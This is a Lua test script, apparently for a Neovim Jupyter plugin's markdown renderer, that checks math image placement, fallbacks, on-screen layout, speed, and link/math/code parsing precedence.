  overlay_ok(k.overlay[1], 0, { { "  ", "Normal" }, { "r1", "TestPH" } }, "indented one-line")
  assert(vim.deep_equal(k.below[1].o.virt_lines, { { { "  ", "Normal" }, { "r2", "TestPH" } } }),
    "6d. indented one-line: virtual line chunks wrong: " .. vim.inspect(k.below[1]))
  -- align = "center", width 80, 20 columns: a pad of 30
  k = placed({ "$$", "x", "$$" }, 1, { align = "center", cols = 20, width = 80 })
  overlay_ok(k.overlay[1], 1, { { string.rep(" ", 30), "Normal" }, { "r1", "TestPH" } }, "center")
  -- centred, but never left of the indent
  k = placed({ string.rep(" ", 40) .. "$$x$$" }, 1, { align = "center", cols = 20, width = 80 })
  overlay_ok(k.overlay[1], 0, { { string.rep(" ", 40), "Normal" }, { "r1", "TestPH" } }, "center, deep indent")
  -- overlay = false: every source line concealed, all rows above the first
  k = placed({ "$$", "x", "$$" }, 1, { overlay = false })
  assert(#k.overlay == 0 and #k.below == 0 and #k.above == 1 and k.total == 4,
    "6d. no overlay S3 R1: " .. vim.inspect(k))
  assert(k.above[1].row == 0 and rows_of(k.above[1].o.virt_lines) == "r1",
    "6d. no overlay S3 R1: virtual lines wrong: " .. vim.inspect(k.above[1]))
  k = placed({ "$$\\frac{a}{b}$$" }, 3, { overlay = false })
  assert(#k.overlay == 0 and #k.below == 0 and #k.above == 1 and k.total == 2,
    "6d. no overlay S1 R3: " .. vim.inspect(k))
  assert(k.above[1].row == 0 and rows_of(k.above[1].o.virt_lines) == "r1,r2,r3",
    "6d. no overlay S1 R3: virtual lines wrong: " .. vim.inspect(k.above[1]))
  -- overlay = true is the default
  k = placed({ "$$", "x", "$$" }, 1, { overlay = true })
  assert(#k.overlay == 1 and #k.above == 0, "6d. overlay = true: " .. vim.inspect(k))
end
print("6d. placement, one mark per source line: S3 R1, S3 R3, S1 R3, S5 R2, wide line, indent, center, "
  .. "overlay = false ok")

-- 6e. an image path that fails leaves the text rendering
do
  local ls = { "$$", "x", "$$", "$$y$$" }
  for what, answer in pairs({
    error = function() error("boom") end,
    ["no rows"] = function() return { cols = 3, hl = "TestPH", text = { "r1" } } end,
    ["rows 0"] = function() return { rows = 0, cols = 3, hl = "TestPH", text = {} } end,
    ["a row missing"] = function() return { rows = 2, cols = 3, hl = "TestPH", text = { "r1" } } end,
    ["no hl"] = function() return { rows = 1, cols = 3, text = { "r1" } } end,
    ["not a table"] = function() return "image" end,
    ["fractional rows"] = function() return { rows = 1.5, cols = 3, hl = "TestPH", text = { "r1", "r2" } } end,
  }) do
    local ctx, calls = fake_ctx(answer)
    local b, ms = render_ctx(ls, ctx)
    assert(#calls == 2, "6e. " .. what .. ": asked " .. #calls .. " times")
    assert(same_marks(mark_list(ms), text_marks(ls)), "6e. " .. what .. ": not the text rendering")
    vim.api.nvim_buf_delete(b, { force = true })
  end
  -- one block an image, the next text: each block on its own
  local ctx = fake_ctx(function(tex) return tex == "x" and image(1) or nil end)
  local b, ms = render_ctx(ls, ctx)
  local overlay3, inline3 = false, false
  for _, m in ipairs(ms) do
    if m[2] == 1 and m[4].virt_text_pos == "overlay" then overlay3 = true end
    if m[2] == 3 and m[4].virt_text_pos == "inline" and m[4].virt_text[1][1] == "y" then inline3 = true end
  end
  assert(overlay3 and inline3, "6e. an image block and a text block side by side wrong")
  vim.api.nvim_buf_delete(b, { force = true })
end
print("6e. a failing or malformed answer keeps the text rendering ok")

-- 6f. on screen: the image rows, then the cell's own rows. The cell's
-- spacer is a leftcol virtual line at the END of its last line (as
-- render.lua anchors it), so the rows hung at column 0 of that line by the
-- markdown renderer (a formula's extra rows, a table's bottom border) show
-- before it.
do
  -- the cell's lines between a line "before" (virtual lines above the
  -- buffer's first line only show once scrolled to) and a line "after"
  local function screen(ls, ctx, rows)
    local b = vim.api.nvim_create_buf(true, false)
    vim.api.nvim_buf_set_lines(b, 0, -1, false, { "before" })
    vim.api.nvim_buf_set_lines(b, -1, -1, false, ls)
    local last = #ls
    vim.api.nvim_buf_set_extmark(b, ns, last, #ls[#ls], {
      virt_lines = { { { "SPACER", "Normal" } } }, virt_lines_leftcol = true,
    })
    MD.render(b, ns, 1, last, 60, ctx)
    vim.api.nvim_buf_set_lines(b, -1, -1, false, { "after" })
    local win = vim.api.nvim_open_win(b, true, { relative = "editor", row = 0, col = 0, width = 60, height = 12 })
    vim.wo[win].conceallevel = 2
    vim.wo[win].concealcursor = "nc"
    vim.wo[win].wrap = true
    vim.api.nvim_win_set_cursor(win, { last + 2, 0 })
    vim.cmd("redraw")
    local pos = vim.fn.win_screenpos(win)
    local out = {}
    for r = 0, rows - 1 do
      local cells = {}
      for c = 1, 20 do cells[#cells + 1] = vim.fn.screenstring(pos[1] + r, pos[2] + c - 1) end
      out[#out + 1] = vim.trim(table.concat(cells))
    end
    vim.api.nvim_win_close(win, true)
    vim.api.nvim_buf_delete(b, { force = true })
    return out
  end
  local s = screen({ "$$\\frac{a}{b}$$" }, fake_ctx(function() return image(3) end), 6)
  assert(table.concat(s, "|") == "before|r1|r2|r3|SPACER|after", "6f. S1 R3 on screen: " .. table.concat(s, "|"))
  s = screen({ "$$", "x", "$$" }, fake_ctx(function() return image(1) end), 6)
  assert(table.concat(s, "|") == "before||r1||SPACER|after", "6f. S3 R1 on screen: " .. table.concat(s, "|"))
  s = screen({ "$$\\frac{a}{b}$$" }, fake_ctx(function() return image(3) end, { overlay = false }), 7)
  assert(table.concat(s, "|") == "before|r1|r2|r3||SPACER|after",
    "6f. no overlay S1 R3 on screen: " .. table.concat(s, "|"))
  s = screen({ "| a | b |", "|---|---|", "| 1 | 2 |" }, nil, 8)
  assert(s[6]:find("└", 1, true) and s[7] == "SPACER" and s[8] == "after",
    "6f. a table's bottom border must come before the cell's spacer: " .. table.concat(s, "|"))
end
print("6f. on screen: image rows and a table's border before the cell's spacer ok")

-- 6g. find_math_spans still runs once per line with a ctx
do
  local real = MD.find_math_spans
  local n = 0
  MD.find_math_spans = function(l) n = n + 1; return real(l) end
  local ls = { "$$x$$", "\\[y\\]", "plain $z$ text", "\\begin{equation}w\\end{equation}" }
  for _, answer in ipairs({ never, function() return image(1) end }) do
    n = 0
    local b = render_ctx(ls, (fake_ctx(answer)))
    vim.api.nvim_buf_delete(b, { force = true })
    assert(n == #ls, "6g. find_math_spans ran " .. n .. " times for " .. #ls .. " lines")
  end
  MD.find_math_spans = real
end
print("6g. find_math_spans once per line ok")

-- 6h. speed: the section-5 inputs, and long blocks, with a ctx
do
  local inputs = {
    string.rep("$a$*b*", 20000),
    string.rep("[a](b)$c$", 20000),
    string.rep("\\(", 20000),
    string.rep("\\\\(", 20000),
    string.rep("$$a", 20000),
  }
  local block = { "$$" }
  for i = 2, 5001 do block[i] = "x_" .. i end
  block[#block + 1] = "$$"
  local singles = {}
  for i = 1, 5000 do singles[i] = "$$x_" .. i .. "$$" end
  for _, answer in ipairs({ never, function() return image(2) end }) do
    for _, ln in ipairs(inputs) do
      local b = vim.api.nvim_create_buf(true, false)
      vim.api.nvim_buf_set_lines(b, 0, -1, false, { ln })
      local t0 = vim.uv.hrtime()
      MD.render(b, ns, 0, 0, 80, fake_ctx(answer))
      local dt = (vim.uv.hrtime() - t0) / 1e6
      assert(dt < 1000, ("6h. %s... took %.0f ms with a ctx"):format(ln:sub(1, 12), dt))
      vim.api.nvim_buf_delete(b, { force = true })
    end
    for what, ls in pairs({ ["a 5002-line block"] = block, ["5000 one-line blocks"] = singles }) do
      local b = vim.api.nvim_create_buf(true, false)
      vim.api.nvim_buf_set_lines(b, 0, -1, false, ls)
      local t0 = vim.uv.hrtime()
      MD.render(b, ns, 0, #ls - 1, 80, fake_ctx(answer))
      local dt = (vim.uv.hrtime() - t0) / 1e6
      assert(dt < 1000, ("6h. %s took %.0f ms with a ctx"):format(what, dt))
      vim.api.nvim_buf_delete(b, { force = true })
    end
  end
end
print("6h. speed with a ctx ok")

-- 7. link/math/code precedence, HTML markup skipping, multi-line \[ blocks,
--    masked emphasis, multi-backtick code spans, homogeneous math fences
do
  -- 7a. links inside math or code spans are ignored; math/code inside link labels survive
  for _, ln in ipairs({ "$T[u](x)$", "`[x](https://a.com)`", "$$[x](https://a.com)$$", "`<https://a.com>`" }) do
    assert(#MD.find_links(ln) == 0, "7a. find_links matched inside math/code: " .. ln)
    for col = 1, #ln do
      assert(MD.link_at(ln, col) == nil, ("7a. link_at matched inside %s at col %d"):format(ln, col))
    end
    local b, _, ms = render_lines({ ln })
    for _, m in ipairs(row_marks(ms, 0)) do
      assert(m[4].hl_group ~= "JupynvimMdLink", "7a. link hl leaked on: " .. ln)
    end
    vim.api.nvim_buf_delete(b, { force = true })
  end
  do
    local ln = "[label $x^2$](https://a.com)"
    assert(MD.link_at(ln, 10) and MD.link_at(ln, 10).url == "https://a.com", "7a. link_at on label with math")
    local b, _, ms = render_lines({ ln })
    local has_link, has_math = false, false
    for _, m in ipairs(row_marks(ms, 0)) do
      if m[4].hl_group == "JupynvimMdLink" then has_link = true end
      if m[4].virt_text and m[4].virt_text[1][1] == "x²" and m[4].virt_text[1][2] == "JupynvimMdMath" then
        has_math = true
      end
    end
    assert(has_link and has_math, "7a. [label $x^2$](url) must render both link and math")
    vim.api.nvim_buf_delete(b, { force = true })
  end
  do
    local ln = "[label with `]` inside](https://a.com)"
    local ls = MD.find_links(ln)
    assert(#ls == 1 and ls[1].url == "https://a.com", "7a. backtick-quoted ] broke link")
    local b, _, ms = render_lines({ ln })
    local has_link, has_code = false, false
    for _, m in ipairs(row_marks(ms, 0)) do
      if m[4].hl_group == "JupynvimMdLink" then has_link = true end
      if m[4].hl_group == "JupynvimMdCode" then has_code = true end
    end
    assert(has_link and has_code, "7a. code span inside link label lost")
    vim.api.nvim_buf_delete(b, { force = true })
  end
  for _, ln in ipairs({ "[t](http://x/$a$)", "[a $b](https://x.com) c$" }) do
    local b, _, ms = render_lines({ ln })
    local has_link, has_math = false, false
    for _, m in ipairs(row_marks(ms, 0)) do
      if m[4].hl_group == "JupynvimMdLink" then has_link = true end
      if m[4].virt_text and m[4].virt_text[1][2] == "JupynvimMdMath" then has_math = true end
    end
    assert(has_link and not has_math, "7a. colliding math span must drop for link: " .. ln)
    vim.api.nvim_buf_delete(b, { force = true })
  end
  do
    local ln = "[costs \\$5](https://x.com/\\$a)"
    local b, _, ms = render_lines({ ln })
    local label_bs = ln:find("\\$5", 1, true)
    local url_bs = ln:find("\\$a", 1, true)
    local saw_label_bs, saw_url_bs = false, false
    for _, m in ipairs(row_marks(ms, 0)) do
      if m[4].conceal == "" and not m[4].virt_text then
        if m[3] == label_bs - 1 and m[4].end_col == label_bs then saw_label_bs = true end
        if m[3] == url_bs - 1 and m[4].end_col == url_bs then saw_url_bs = true end
      end
    end
    assert(saw_label_bs and not saw_url_bs, "7a. escaped $ conceal wrong across link label/url")
    vim.api.nvim_buf_delete(b, { force = true })
  end
  do
    local ln_auto = "[price $5](https://evil.example) <https://docs.example> end$"
    local col_auto = ln_auto:find("docs.example", 1, true)
    local got_auto = MD.link_at(ln_auto, col_auto)
    assert(got_auto and got_auto.url == "https://docs.example",
      "7a. link_at on autolink after dropped math span: " .. vim.inspect(got_auto))

    local ln_bare = "[price $5](https://evil.example) https://docs.example end$"
    local col_bare = ln_bare:find("docs.example", 1, true)
    local got_bare = MD.link_at(ln_bare, col_bare)
    assert(got_bare and got_bare.url == "https://docs.example",
      "7a. link_at on bare url after dropped math span: " .. vim.inspect(got_bare))

    local ln_bt = "See [q](https://example.com/?x=`a) and `b`!"
    local bt_links = MD.find_links(ln_bt)
    assert(#bt_links == 1 and bt_links[1].url == "https://example.com/?x=`a",
      "7a. backtick inside (url) broke link: " .. vim.inspect(bt_links))

    local ln_bt_after = "See [q](https://evil.example/?x=`a) <https://docs.example> `b`"
    local col_bt = ln_bt_after:find("docs.example", 1, true)
    local got_bt = MD.link_at(ln_bt_after, col_bt)
    assert(got_bt and got_bt.url == "https://docs.example",
      "7a. link_at after dropped code span: " .. vim.inspect(got_bt))

    local ln_math_link = "[price $5](https://evil.example) and [docs](https://docs.example) end$"
    local math_links = MD.find_links(ln_math_link)
    assert(#math_links == 2 and math_links[2].url == "https://docs.example",
      "7a. doomed math span hid later [text](url): " .. vim.inspect(math_links))
    local col_ml = ln_math_link:find("docs", 1, true)
    local got_ml = MD.link_at(ln_math_link, col_ml)
    assert(got_ml and got_ml.url == "https://docs.example",
      "7a. link_at on [docs] after doomed math span: " .. vim.inspect(got_ml))
    local bml, _, msml = render_lines({ ln_math_link })
    local ml_labels = {}
    for _, m in ipairs(row_marks(msml, 0)) do
      if m[4].hl_group == "JupynvimMdLink" then
        ml_labels[#ml_labels + 1] = ln_math_link:sub(m[3] + 1, m[4].end_col)
      end
      assert(not (m[4].virt_text and m[4].virt_text[1][2] == "JupynvimMdMath"),
        "7a. doomed math span rendered over [docs]")
    end
    table.sort(ml_labels)
    assert(#ml_labels == 2 and ml_labels[1] == "docs" and ml_labels[2] == "price $5",
      "7a. rendered link labels after doomed math span: " .. vim.inspect(ml_labels))
    vim.api.nvim_buf_delete(bml, { force = true })

    local ln_code_link = "See [q](https://evil.example/?x=`a) and [docs](https://docs.example) `b`!"
    local code_links = MD.find_links(ln_code_link)
    assert(#code_links == 2 and code_links[2].url == "https://docs.example",
      "7a. doomed code span hid later [text](url): " .. vim.inspect(code_links))
    local col_cl = ln_code_link:find("docs", 1, true)
    local got_cl = MD.link_at(ln_code_link, col_cl)
    assert(got_cl and got_cl.url == "https://docs.example",
      "7a. link_at on [docs] after doomed code span: " .. vim.inspect(got_cl))
    local bcl, _, mscl = render_lines({ ln_code_link })
    local cl_labels = {}
    for _, m in ipairs(row_marks(mscl, 0)) do
      if m[4].hl_group == "JupynvimMdLink" then
        cl_labels[#cl_labels + 1] = ln_code_link:sub(m[3] + 1, m[4].end_col)
      end
      assert(m[4].hl_group ~= "JupynvimMdCode", "7a. doomed code span rendered over [docs]")
    end
    table.sort(cl_labels)
    assert(#cl_labels == 2 and cl_labels[1] == "docs" and cl_labels[2] == "q",
      "7a. rendered link labels after doomed code span: " .. vim.inspect(cl_labels))
    vim.api.nvim_buf_delete(bcl, { force = true })

    local ln_code_then_quoted = "See [q](https://evil.example/?x=`a) and [docs](https://docs.example) ` and [k `]` v](https://after.example)"
    local cql = MD.find_links(ln_code_then_quoted)
    assert(#cql == 3 and cql[2].url == "https://docs.example" and cql[3].url == "https://after.example",
      "7a. link with backtick-quoted ] after dropped code span: " .. vim.inspect(cql))
  end
  print("7a. link/math/code precedence ok")

  -- 7b. HTML comments, tags and angle-bracket autolinks skip math; math keeps `<...>`
  assert(#spans('<a href="https://x.com/$x$">text</a>') == 0, "7b. $x$ inside HTML tag attr")
  assert(#spans("<!-- $x$ -->") == 0, "7b. $x$ inside HTML comment")
  assert(#spans("<!-- unclosed $x$") == 0, "7b. $x$ inside unclosed HTML comment")
  assert(#spans("<https://example.com/$x$>") == 0, "7b. $x$ inside angle autolink")
  local tag_then = spans('<a href="$x$">$y$</a>')
  assert(#tag_then == 1 and tag_then[1].inner == "y", "7b. $y$ after HTML tag lost")
  local in_m1 = spans("$a <b> c$")
  assert(#in_m1 == 1 and in_m1[1].inner == "a <b> c", "7b. $a <b> c$ broke")
  local in_m2 = spans("$x<y>z$")
  assert(#in_m2 == 1 and in_m2[1].inner == "x<y>z", "7b. $x<y>z$ broke")
  for _, case in ipairs({
    { "<a repeated", string.rep("<a ", 10000) },
    { "<a long spaces", "<a" .. string.rep(" ", 30000) },
  }) do
    local b, dt = render_lines({ case[2] })
    assert(dt < 200, ("7b. %s took %.0f ms, want < 200"):format(case[1], dt))
    vim.api.nvim_buf_delete(b, { force = true })
  end
  print("7b. HTML comment/tag/autolink skip and perf ok")

  -- 7c. multi-line `\[ expr` and `\\[ expr` blocks vs `\[1]` prose
  do
    local ls1 = { "\\[ a", "b", "\\]" }
    local c1 = asks(ls1)
    assert(#c1 == 1 and c1[1][1] == " a\nb", "7c. \\[ a / b / \\] asked " .. vim.inspect(c1))
    spec_is(c1[1], 0, 2, 0, 80, "\\[ a / b / \\]")
    local ctx1 = fake_ctx(never)
    local b1, ms1 = render_ctx(ls1, ctx1)
    local ok1, why1 = same_marks(mark_list(ms1), text_marks(ls1))
    assert(ok1, "7c. \\[ a replay identity failed: " .. tostring(why1))
    vim.api.nvim_buf_delete(b1, { force = true })

    local ls2 = { "\\\\[ a", "b", "c \\\\]" }
    local c2 = asks(ls2)
    assert(#c2 == 1 and c2[1][1] == " a\nb\nc ", "7c. \\\\[ a / b / c \\\\] asked " .. vim.inspect(c2))
    local ctx2 = fake_ctx(never)
    local b2, ms2 = render_ctx(ls2, ctx2)
    local ok2, why2 = same_marks(mark_list(ms2), text_marks(ls2))
    assert(ok2, "7c. \\\\[ a replay identity failed: " .. tostring(why2))
    vim.api.nvim_buf_delete(b2, { force = true })

    for _, prose in ipairs({
      { "\\[1] prose", "more prose" },
      { "\\[ a", "", "b", "\\]" },
      { "\\[ a", "```", "\\]", "```" },
      { "\\[1] see table", "| tok | desc |", "|---|---|", "| \\] | close |", "# Heading" },
      { "\\[1] Smith et al.", "proved \\[x > 0\\] holds." },
      { "\\[1] Note", "writing `\\]` closes math." },
    }) do
      local cp = asks(prose)
      assert(#cp == 0, "7c. non-block prose asked ctx: " .. vim.inspect(prose))
      local bp, _, msp = render_lines(prose)
      for _, m in ipairs(row_marks(msp, 0)) do
        assert(m[4].line_hl_group ~= "JupynvimMdMathBlock", "7c. prose became MathBlock: " .. prose[1])
      end
      vim.api.nvim_buf_delete(bp, { force = true })
    end

    -- `\[1]` before a pipe table, display opener, or single-line `\[ ... \]`
    -- must stay prose and leave the following block intact
    for _, case in ipairs({
      {
        name = "table then \\[ a",
        ls = { "\\[1] see table", "| k |", "|---|", "| v |", "\\[ a", "b \\]" },
        want_tex = " a\nb ", first = 4, last = 5,
      },
      {
        name = "bare \\[ after \\[1]",
        ls = { "\\[1] Consider:", "\\[", "x^2", "\\]" },
        want_tex = "x^2", first = 1, last = 3,
      },
      {
        name = "$$ block with \\] after \\[1]",
        ls = { "\\[1] note", "$$", "a \\]", "$$", "rest" },
        want_tex = "a \\]", first = 1, last = 3,
      },
      {
        name = "single-line \\[ ... \\] after \\[1]",
        ls = { "\\[1] Let $x$ be real:", "\\[ x^2 \\ge 0 \\]" },
        want_tex = " x^2 \\ge 0 ", first = 1, last = 1,
      },
      {
        name = "non-blank \\\\[ expr after \\[1]",
        ls = { "\\[1] Consider:", "\\\\[ a + b", "= c \\\\]" },
        want_tex = " a + b\n= c ", first = 1, last = 2,
      },
      {
        name = "non-blank \\\\[ \\sqrt[3]{x} after \\[1]",
        ls = { "\\[1] Consider:", "\\\\[ \\sqrt[3]{x}", "= c \\\\]" },
        want_tex = " \\sqrt[3]{x}\n= c ", first = 1, last = 2,
      },
      {
        name = "bare \\\\[ after \\[1]",
        ls = { "\\[1] Consider:", "\\\\[", "x^2", "\\\\]" },
        want_tex = "x^2", first = 1, last = 3,
      },
      {
        name = "single-line \\\\[ ... \\\\] after \\[1]",
        ls = { "\\[1] Let $x$ be real:", "\\\\[ x^2 \\ge 0 \\\\]" },
        want_tex = " x^2 \\ge 0 ", first = 1, last = 1,
      },
    }) do
      local cc = asks(case.ls)
      assert(#cc == 1 and cc[1][1] == case.want_tex,
        ("7c. %s asked %s, want %q"):format(case.name, vim.inspect(cc), case.want_tex))
      spec_is(cc[1], case.first, case.last, 0, 80, case.name)
      local bc, _, msc = render_lines(case.ls)
      for _, m in ipairs(row_marks(msc, 0)) do
        assert(m[4].line_hl_group ~= "JupynvimMdMathBlock", "7c. " .. case.name .. ": row 0 became MathBlock")
      end
      vim.api.nvim_buf_delete(bc, { force = true })
    end

    -- non-display \begin{cases} and \\[1ex] row spacing inside `\[ ... \]`
    for _, case in ipairs({
      {
        name = "cases inside \\[",
        ls = { "\\[ f(x) =", "\\begin{cases} x \\\\ -x \\end{cases}", "\\]" },
        want_tex = " f(x) =\n\\begin{cases} x \\\\ -x \\end{cases}",
      },
      {
        name = "\\\\[1ex] inside \\[",
        ls = { "\\[ a", "\\\\[1ex]", "b", "\\]" },
        want_tex = " a\n\\\\[1ex]\nb",
      },
    }) do
      local cc = asks(case.ls)
      assert(#cc == 1 and cc[1][1] == case.want_tex,
        ("7c. %s asked %s"):format(case.name, vim.inspect(cc)))
      local bc, msc = render_ctx(case.ls, fake_ctx(never))
      local okc, whyc = same_marks(mark_list(msc), text_marks(case.ls))
      assert(okc, "7c. " .. case.name .. " replay identity failed: " .. tostring(whyc))
      vim.api.nvim_buf_delete(bc, { force = true })
    end

    -- two back-to-back `\[ expr` blocks in the same paragraph
    do
      local ls_two = { "\\[ a", "b \\]", "\\[ c", "d \\]" }
      local c_two = asks(ls_two)
      assert(#c_two == 2 and c_two[1][1] == " a\nb " and c_two[2][1] == " c\nd ",
        "7c. back-to-back \\[ blocks: " .. vim.inspect(c_two))
      spec_is(c_two[1], 0, 1, 0, 80, "back-to-back first")
      spec_is(c_two[2], 2, 3, 0, 80, "back-to-back second")
    end

    local prose_many = {}
    for i = 1, 2000 do prose_many[i] = "\\[" .. i .. "] item" end
    local bm, dtm = render_lines(prose_many)
    assert(dtm < 500, ("7c. 2000 \\[i] lines took %.0f ms"):format(dtm))
    vim.api.nvim_buf_delete(bm, { force = true })
  end
  print("7c. multi-line \\[ expr opener and \\[1] prose ok")

  -- 7d. 1:1 masked emphasis/bold/strike and multi-backtick code spans
  do
    for _, ln in ipairs({ "`*a*`", "`_a_`", "`**a**`", "`~~a~~`" }) do
      local b, _, ms = render_lines({ ln })
      local has_code = false
      for _, m in ipairs(row_marks(ms, 0)) do
        if m[4].hl_group == "JupynvimMdCode" then has_code = true end
        assert(m[4].hl_group ~= "JupynvimMdEm"
          and m[4].hl_group ~= "JupynvimMdBold"
          and m[4].hl_group ~= "JupynvimMdStrike",
          "7d. emphasis leaked inside code span: " .. ln)
      end
      assert(has_code, "7d. code hl missing: " .. ln)
      vim.api.nvim_buf_delete(b, { force = true })
    end
    do
      local ln = "``a`` and `` x ` y ``"
      local b, _, ms = render_lines({ ln })
      local codes = {}
      for _, m in ipairs(row_marks(ms, 0)) do
        if m[4].hl_group == "JupynvimMdCode" then
          codes[#codes + 1] = ln:sub(m[3] + 1, m[4].end_col)
        end
      end
      table.sort(codes)
      assert(#codes == 2 and codes[1] == " x ` y " and codes[2] == "a",
        "7d. multi-backtick code spans wrong: " .. vim.inspect(codes))
      vim.api.nvim_buf_delete(b, { force = true })
    end
    do
      local ln = "**see $x * y$ here**"
      local b, _, ms = render_lines({ ln })
      local has_bold, has_math, has_em = false, false, false
      for _, m in ipairs(row_marks(ms, 0)) do
        if m[4].hl_group == "JupynvimMdBold" then has_bold = true end
        if m[4].hl_group == "JupynvimMdEm" then has_em = true end
        if m[4].virt_text and m[4].virt_text[1][1] == "x * y" then has_math = true end
      end
      assert(has_bold and has_math and not has_em, "7d. **see $x * y$ here** wrong")
      vim.api.nvim_buf_delete(b, { force = true })
    end
    for _, ln in ipairs({ "$x$_em_", "_$x$_" }) do
      local b, _, ms = render_lines({ ln })
      local has_em, has_math = false, false
      for _, m in ipairs(row_marks(ms, 0)) do
        if m[4].hl_group == "JupynvimMdEm" then has_em = true end
        if m[4].virt_text and m[4].virt_text[1][1] == "x" then has_math = true end
      end
      assert(has_em and has_math, "7d. underscore emphasis next to/around math failed: " .. ln)
      vim.api.nvim_buf_delete(b, { force = true })
    end
    do
      local b, _, ms = render_lines({ "Heading with `c` and $x^2$", "===" })
      local has_h1, has_code, has_math = false, false, false
      for _, m in ipairs(row_marks(ms, 0)) do
        if m[4].line_hl_group == "JupynvimMdH1" then has_h1 = true end
        if m[4].hl_group == "JupynvimMdCode" then has_code = true end
        if m[4].virt_text and m[4].virt_text[1][1] == "x²" and m[4].virt_text[1][2] == "JupynvimMdMath" then
          has_math = true
        end
      end
      assert(has_h1 and has_code and has_math, "7d. setext heading with code + math wrong")
      vim.api.nvim_buf_delete(b, { force = true })
    end
    do
      local ln = "[link](https://example.com/foo_bar_baz) and [b](https://example.com/**x**)"
      local b, _, ms = render_lines({ ln })
      for _, m in ipairs(row_marks(ms, 0)) do
        assert(m[4].hl_group ~= "JupynvimMdEm" and m[4].hl_group ~= "JupynvimMdBold",
          "7d. emphasis leaked into link URL")
      end
      vim.api.nvim_buf_delete(b, { force = true })
    end
  end
  print("7d. masked emphasis and multi-backtick code spans ok")

  -- 7e. homogeneous math fences
  do
    local mixed_bt = { "```~math", "x^2", "```" }
    assert(#asks(mixed_bt) == 0, "7e. ```~math must not be a math fence")
    local b1, _, ms1 = render_lines(mixed_bt)
    local is_code = false
    for _, m in ipairs(row_marks(ms1, 1)) do
      if m[4].line_hl_group == "JupynvimMdCode" then is_code = true end
      assert(m[4].line_hl_group ~= "JupynvimMdMathBlock", "7e. ```~math rendered as math")
    end
    assert(is_code, "7e. ```~math should render as code fence")
    vim.api.nvim_buf_delete(b1, { force = true })

    local mixed_tilde = { "`~~math", "x^2", "~~~" }
    assert(#asks(mixed_tilde) == 0, "7e. `~~math must not be a math fence")
    local b2, _, ms2 = render_lines(mixed_tilde)
    for _, m in ipairs(row_marks(ms2, 1)) do
      assert(m[4].line_hl_group ~= "JupynvimMdMathBlock", "7e. `~~math rendered as math")
    end
    vim.api.nvim_buf_delete(b2, { force = true })

    assert(#asks({ "````math", "x^2", "````" }) == 1, "7e. ````math should be a math fence")
    assert(#asks({ "~~~~MATH", "x^2", "~~~~" }) == 1, "7e. ~~~~MATH should be a math fence")
  end
  print("7e. homogeneous math fences ok")

  -- 7f. find_math_spans runs at most once per line across inline constructs and \[1] look-ahead
  do
    local real = MD.find_math_spans
    local counts = {}
    local n = 0
    MD.find_math_spans = function(l)
      n = n + 1
      counts[l] = (counts[l] or 0) + 1
      return real(l)
    end
    local ls = {
      "# Head with `code` and $x$",
      "> Quote [link $a$](https://x.com) and `c`",
      "- Bullet `*a*` and $y$",
      "1. Numbered ``b`` and $z$",
      "Plain [t](https://x.com) and $w$",
      "\\[1] Smith et al.",
      "proved \\[x > 0\\] holds.",
      "\\[1] Note",
      "writing `\\]` closes math.",
      "Setext `code` and $q$",
      "===",
    }
    local b = render_ctx(ls, fake_ctx(never))
    vim.api.nvim_buf_delete(b, { force = true })
    MD.find_math_spans = real
    assert(n == #ls, "7f. find_math_spans ran " .. n .. " times for " .. #ls .. " lines")
    for line_txt, c in pairs(counts) do
      assert(c == 1, ("7f. find_math_spans ran %d times on %q"):format(c, line_txt))
    end
  end
  print("7f. find_math_spans once per line across inline constructs and look-ahead ok")
end

print("ALL MARKDOWN CHECKS PASSED")
vim.cmd("qa!")
